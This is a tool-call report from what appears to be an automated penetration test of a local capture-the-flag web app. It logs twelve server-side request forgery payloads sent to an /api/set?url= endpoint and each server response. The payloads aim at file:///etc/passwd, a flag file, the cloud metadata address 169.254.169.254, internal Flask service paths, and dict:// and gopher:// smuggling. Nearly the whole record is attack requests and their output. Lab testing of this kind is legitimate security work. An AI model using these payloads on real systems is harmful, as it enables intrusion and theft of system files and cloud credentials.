# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: ssrf_protocol_enum_12payloads
- **Call ID**: 3JOFIEx0gdoxAZ3M0k0vHrGhZfO

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32769
concurrent: 12
delay-seconds: 0
https: auto
max-body-size: 8192
method: GET
paths: |-
    /api/set?url=http://flask_api:8081/script
    /api/set?url=http://flask_api:8081/
    /api/set?url=http://flask_api:8081/source
    /api/set?url=http://flask_api:8081/config
    /api/set?url=http://flask_api:8081/__debugger__
    /api/set?url=file:///etc/passwd
    /api/set?url=file:///FLAG.txt
    /api/set?url=http://127.0.0.1:8081/
    /api/set?url=http://127.0.0.1:32769/
    /api/set?url=http://169.254.169.254/latest/meta-data/
    /api/set?url=dict://127.0.0.1:8081/
    /api/set?url=gopher://127.0.0.1:8081/_GET%20/%20HTTP/1.1%0d%0a%0d%0a
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 12
[info] Concurrency: 12, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/12] /api/set?url=http://flask_api:8081/script -> Status: 200, Size: 44 bytes
[info] [11/12] /api/set?url=dict://127.0.0.1:8081/ -> Status: 200, Size: 38 bytes
[info] [6/12] /api/set?url=file:///etc/passwd -> Status: 200, Size: 34 bytes
[info] [12/12] /api/set?url=gopher://127.0.0.1:8081/_GET%20/%20HTTP/1.1%0d%0a%0d%0a -> Status: 200, Size: 59 bytes
[info] [8/12] /api/set?url=http://127.0.0.1:8081/ -> Status: 200, Size: 38 bytes
[info] [2/12] /api/set?url=http://flask_api:8081/ -> Status: 200, Size: 38 bytes
[info] [7/12] /api/set?url=file:///FLAG.txt -> Status: 200, Size: 32 bytes
[info] [5/12] /api/set?url=http://flask_api:8081/__debugger__ -> Status: 200, Size: 50 bytes
[info] [3/12] /api/set?url=http://flask_api:8081/source -> Status: 200, Size: 44 bytes
[info] [10/12] /api/set?url=http://169.254.169.254/latest/meta-data/ -> Status: 200, Size: 56 bytes
[info] [9/12] /api/set?url=http://127.0.0.1:32769/ -> Status: 200, Size: 39 bytes
[info] [4/12] /api/set?url=http://flask_api:8081/config -> Status: 200, Size: 44 bytes
[info] === Batch Request Summary ===
[info] Total: 12, Success: 12, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1943678292.txt
[info] === Batch HTTP Request Results ===
Total Requests: 12
Successful: 12
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /api/set?url=http://flask_api:8081/script
Status: 200
Size: 44 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:02:06 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 44

API URL set to: http://flask_api:8081/script

--- Request #11 ---
Path: /api/set?url=dict://127.0.0.1:8081/
Status: 200
Size: 38 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:02:06 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 38

API URL set to: dict://127.0.0.1:8081/

--- Request #6 ---
Path: /api/set?url=file:///etc/passwd
Status: 200
Size: 34 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:02:06 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 34

API URL set to: file:///etc/passwd

--- Request #12 ---
Path: /api/set?url=gopher://127.0.0.1:8081/_GET%20/%20HTTP/1.1%0d%0a%0d%0a
Status: 200
Size: 59 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:02:06 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 59

API URL set to: gopher://127.0.0.1:8081/_GET / HTTP/1.1



--- Request #8 ---
Path: /api/set?url=http://127.0.0.1:8081/
Status: 200
Size: 38 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:02:06 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 38

API URL set to: http://127.0.0.1:8081/

--- Request #2 ---
Path: /api/set?url=http://flask_api:8081/
Status: 200
Size: 38 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:02:06 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 38

API URL set to: http://flask_api:8081/

--- Request #7 ---
Path: /api/set?url=file:///FLAG.txt
Status: 200
Size: 32 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:02:06 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 32

API URL set to: file:///FLAG.txt

--- Request #5 ---
Path: /api/set?url=http://flask_api:8081/__debugger__
Status: 200
Size: 50 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:02:06 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 50

API URL set to: http://flask_api:8081/__debugger__

--- Request #3 ---
Path: /api/set?url=http://flask_api:8081/source
Status: 200
Size: 44 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:02:06 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 44

API URL set to: http://flask_api:8081/source

--- Request #10 ---
Path: /api/set?url=http://169.254.169.254/latest/meta-data/
Status: 200
Size: 56 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:02:06 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 56

API URL set to: http://169.254.169.254/latest/meta-data/

--- Request #9 ---
Path: /api/set?url=http://127.0.0.1:32769/
Status: 200
Size: 39 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:02:06 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 39

API URL set to: http://127.0.0.1:32769/

--- Request #4 ---
Path: /api/set?url=http://flask_api:8081/config
Status: 200
Size: 44 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:02:06 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 44

API URL set to: http://flask_api:8081/config


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /api/set?url=http://flask_api:8081/script          200      44        
[info] 11     /api/set?url=dict://127.0.0.1:8081/                200      38        
[info] 6      /api/set?url=file:///etc/passwd                    200      34        
[info] 12     /api/set?url=gopher://127.0.0.1:8081/_GET%20/...   200      59        
[info] 8      /api/set?url=http://127.0.0.1:8081/                200      38        
[info] 2      /api/set?url=http://flask_api:8081/                200      38        
[info] 7      /api/set?url=file:///FLAG.txt                      200      32        
[info] 5      /api/set?url=http://flask_api:8081/__debugger__    200      50        
[info] 3      /api/set?url=http://flask_api:8081/source          200      44        
[info] 10     /api/set?url=http://169.254.169.254/latest/me...   200      56        
[info] 9      /api/set?url=http://127.0.0.1:32769/               200      39        
[info] 4      /api/set?url=http://flask_api:8081/config          200      44        
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
